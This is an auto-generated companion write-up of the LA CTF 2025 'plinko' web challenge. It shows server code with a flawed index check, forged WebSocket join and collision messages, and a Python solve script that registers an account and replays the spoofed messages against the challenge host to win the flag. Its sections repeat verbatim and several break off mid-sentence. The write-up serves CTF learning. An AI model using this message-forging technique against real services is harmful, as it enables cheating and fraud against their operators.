# plinko

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AB03CA4E0B3DADC9`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2025/web/plinko/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2025/web/plinko/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LA CTF 2025
**Difficulty:** 

## Description

Contributor: @siunam, @ensy.zip, @ozetta, @YMD, @vow Solved by: @siunam 98 solves / 336 points Author: @chinmay Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Contributor: @siunam, @ensy.zip, @ozetta, @YMD, @vow Solved by: @siunam 98 solves / 336 points Author: @chinmay Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for plinko and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, dig

## Phases

### enumeration: Enumeration

Index page: When we go to /, it redirects us to /login, which means we need to be authenticated first. Let's create an account! After that, we're redirected to the index page. In here, we can click button "Drop a ball ($100)" to play a game. When we get $10,000, we can get a prize: As the challenge name suggested, this game is called "Plinko", which is a popular casino game. Hmm... Since this is a web game, it's common that the client and server communication happened through WebSocket. If we lo

Documented artifact:
{
    "msgType": "join",
    "ballPos": {
        "x": 500,
        "y": 10
    },
    "ballVelo": {
        "x": 0,
        "y": 0
    },
    "time": 0
}

**Expected:** {"message":"Welcome to the Plinko game!"}
...
const WebSocket = require('ws');
[...]
const flag = process.env.FLAG || '<REDACTED_FLAG>';
[...]
const wss = new WebSocket.Server({ noServer: true });
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            [...]
        }
        [...]
    });
  } catch (error) {
    [...]
  }
});
...
[...]
// landing zone money multipliers
const multipliers = [
    10.0, 6.24, 3.66, 1.98, 0.95, 0.39, 0.12, 0.02, 0.0015, 0.0, 
    0.0015, 0.02, 0.12, 0.39, 0.95, 1.98, 3.66, 6.24, 10.0
  ];
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            let index = Math.floor(ballPos.x/(1000/19));
            if (index=multipliers.length) index = multipliers.length-1;
            let points = multipliers[index]*100;
            users[req.session['user']].points +=points;
            if (users[req.session['user']].points>10000) socketSend(ws, points+flag, () =>

### enumeration: Enumeration (command 2)

Index page: When we go to /, it redirects us to /login, which means we need to be authenticated first. Let's create an account! After that, we're redirected to the index page. In here, we can click button "Drop a ball ($100)" to play a game. When we get $10,000, we can get a prize: As the challenge name suggested, this game is called "Plinko", which is a popular casino game. Hmm... Since this is a web game, it's common that the client and server communication happened through WebSocket. If we lo

Documented artifact:
{
    "msgType": "collision",
    "velocity": {
        "x": 0,
        "y": 5.277777777777792
    },
    "position": {
        "x": 500,
        "y": 62.77777777777793
    },
    "obsPosition": {
        "x": 500,
        "y": 75
    },
    "time": 316.6666666666667
}

**Expected:** {"message":"Welcome to the Plinko game!"}
...
const WebSocket = require('ws');
[...]
const flag = process.env.FLAG || '<REDACTED_FLAG>';
[...]
const wss = new WebSocket.Server({ noServer: true });
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            [...]
        }
        [...]
    });
  } catch (error) {
    [...]
  }
});
...
[...]
// landing zone money multipliers
const multipliers = [
    10.0, 6.24, 3.66, 1.98, 0.95, 0.39, 0.12, 0.02, 0.0015, 0.0, 
    0.0015, 0.02, 0.12, 0.39, 0.95, 1.98, 3.66, 6.24, 10.0
  ];
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            let index = Math.floor(ballPos.x/(1000/19));
            if (index=multipliers.length) index = multipliers.length-1;
            let points = multipliers[index]*100;
            users[req.session['user']].points +=points;
            if (users[req.session['user']].points>10000) socketSend(ws, points+flag, () =>

### enumeration: Enumeration (command 3)

Index page: When we go to /, it redirects us to /login, which means we need to be authenticated first. Let's create an account! After that, we're redirected to the index page. In here, we can click button "Drop a ball ($100)" to play a game. When we get $10,000, we can get a prize: As the challenge name suggested, this game is called "Plinko", which is a popular casino game. Hmm... Since this is a web game, it's common that the client and server communication happened through WebSocket. If we lo

Documented artifact:
{
    "y": -3.149669176275241,
    "x": -0.3276611936123577
}

**Expected:** {"message":"Welcome to the Plinko game!"}
...
const WebSocket = require('ws');
[...]
const flag = process.env.FLAG || '<REDACTED_FLAG>';
[...]
const wss = new WebSocket.Server({ noServer: true });
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            [...]
        }
        [...]
    });
  } catch (error) {
    [...]
  }
});
...
[...]
// landing zone money multipliers
const multipliers = [
    10.0, 6.24, 3.66, 1.98, 0.95, 0.39, 0.12, 0.02, 0.0015, 0.0, 
    0.0015, 0.02, 0.12, 0.39, 0.95, 1.98, 3.66, 6.24, 10.0
  ];
[...]
wss.on('connection', (ws, req) => {
  try {
    [...]
    ws.on('message', (message) => {
        [...]
        if (pinPos.x==500 && pinPos.y==1000) {
            // ground
            let index = Math.floor(ballPos.x/(1000/19));
            if (index=multipliers.length) index = multipliers.length-1;
            let points = multipliers[index]*100;
            users[req.session['user']].points +=points;
            if (users[req.session['user']].points>10000) socketSend(ws, points+flag, () =>

### exploitation: Exploitation

Armed with above information, we can cheat in this game and get $10,000 for the flag! To do so, we need to send the following WebSocket messages 11 times to get $10,000: Initial ball message: Collision message: To automate the above steps, I've written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

Documented artifact:
{
    "msgType": "join",
    "ballPos": {
        "x": 500,
        "y": 1000
    },
    "ballVelo": {
        "x": 0,
        "y": 0
    },
    "time": 0
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2025/web/plinko)-[2025.02.11|15:38:34(HKT)]
└> python3 solve.py
[*] Registering a new account. Username and password: <REDACTED_SECRET>
[*] Current points: 9900 
[+] Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

Armed with above information, we can cheat in this game and get $10,000 for the flag! To do so, we need to send the following WebSocket messages 11 times to get $10,000: Initial ball message: Collision message: To automate the above steps, I've written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

Documented artifact:
{
    "msgType": "collision",
    "velocity": {
        "x": 0,
        "y": 0
    },
    "position": {
        "x": 0,
        "y": 1000
    },
    "obsPosition": {
        "x": 500,
        "y": 1000
    },
    "time": 0
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2025/web/plinko)-[2025.02.11|15:38:34(HKT)]
└> python3 solve.py
[*] Registering a new account. Username and password: <REDACTED_SECRET>
[*] Current points: 9900 
[+] Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 3)

Armed with above information, we can cheat in this game and get $10,000 for the flag! To do so, we need to send the following WebSocket messages 11 times to get $10,000: Initial ball message: Collision message: To automate the above steps, I've written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
import requests
import string
import random
import websocket
import json

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.websocketUrl = f'ws://{baseUrl.split("http://")[1]}/' if baseUrl.startswith('http://') else f'wss://{baseUrl.split("https://")[1]}/'
        self.session = requests.session()
        self.currentPoints = 1000
        self.REGISTER_ENDPOINT = '/signup'
        self.RANDOM_USERNAME_AND_PASSWORD = ''.join(random.choice(string.ascii_letters) for i in range(10))
        self.INITIAL_BALL_MESSAGE = '{"msgType":"join","ballPos":{"x":500,"y":1000},"ballVelo":{"x":0,"y":0},"time":0}'
        self.COLLISION_MESSAGE = '{"msgType":"collision","velocity":{"x":0,"y":0},"position":{"x":0,"y":1000},"obsPosition":{"x":500,"y":1000},"time":0}'
        self.WEBSOCKET_MESSAGES = [self.INITIAL_BALL_MESSAGE, self.COLLISION_MESSAGE]
        self.ATTEMPTS_TO_WIN = 11

    def register(self):
        print(f'[*] Registering a new account. Username and password: <REDACTED_SECRET>')
        data = {
            'username': self.RANDOM_USERNAME_AND_PASSWORD,
            'password': self.RANDOM_USERNAME_AND_PASSWORD
        }
        response = self.session.post(f'{self.baseUrl}{self.REGISTER_ENDPOINT}', json=data)
        if response.status_code != 200:
            print('[-] Unable to register a new account')
            exit(0)

    def sendWebsocketMessage(self):
        sessionCookie = self.session.cookies.get('connect.sid')
        ws = websocket.create_connection(self.websocketUrl, header=[f'Cookie: connect.sid={sessionCookie}'])

        for message in self.WEBSOCKET_MESSAGES:
            print(f'[*] Current points: {self.currentPoints:<5}', end='\r')

            ws.send(message)
            result = ws.recv()
            try:
                if message == self.WEBSOCKET_MESSAGES[0]:
                    self.currentPoints -= 100

                newPoints = int(result)
                self.currentPoints += newPoints
            except ValueError:
                pass

            try:
                message = json.loads(result)
            except json.decoder.JSONDecodeError as error:
                flag = result.replace('1000', '')
                print(f'\n[+] Flag: {flag}')

        ws.close()

    def solve(self):
        self.register()
        for _ in range(self.ATTEMPTS_TO_WIN):
            self.sendWebsocketMessage()

if __name__ == '__main__':
    baseUrl = 'https://plinko.chall.lac.tf'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2025/web/plinko)-[2025.02.11|15:38:34(HKT)]
└> python3 solve.py
[*] Registering a new account. Username and password: <REDACTED_SECRET>
[*] Current points: 9900 
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2025/web/plinko/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2025/web/plinko/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
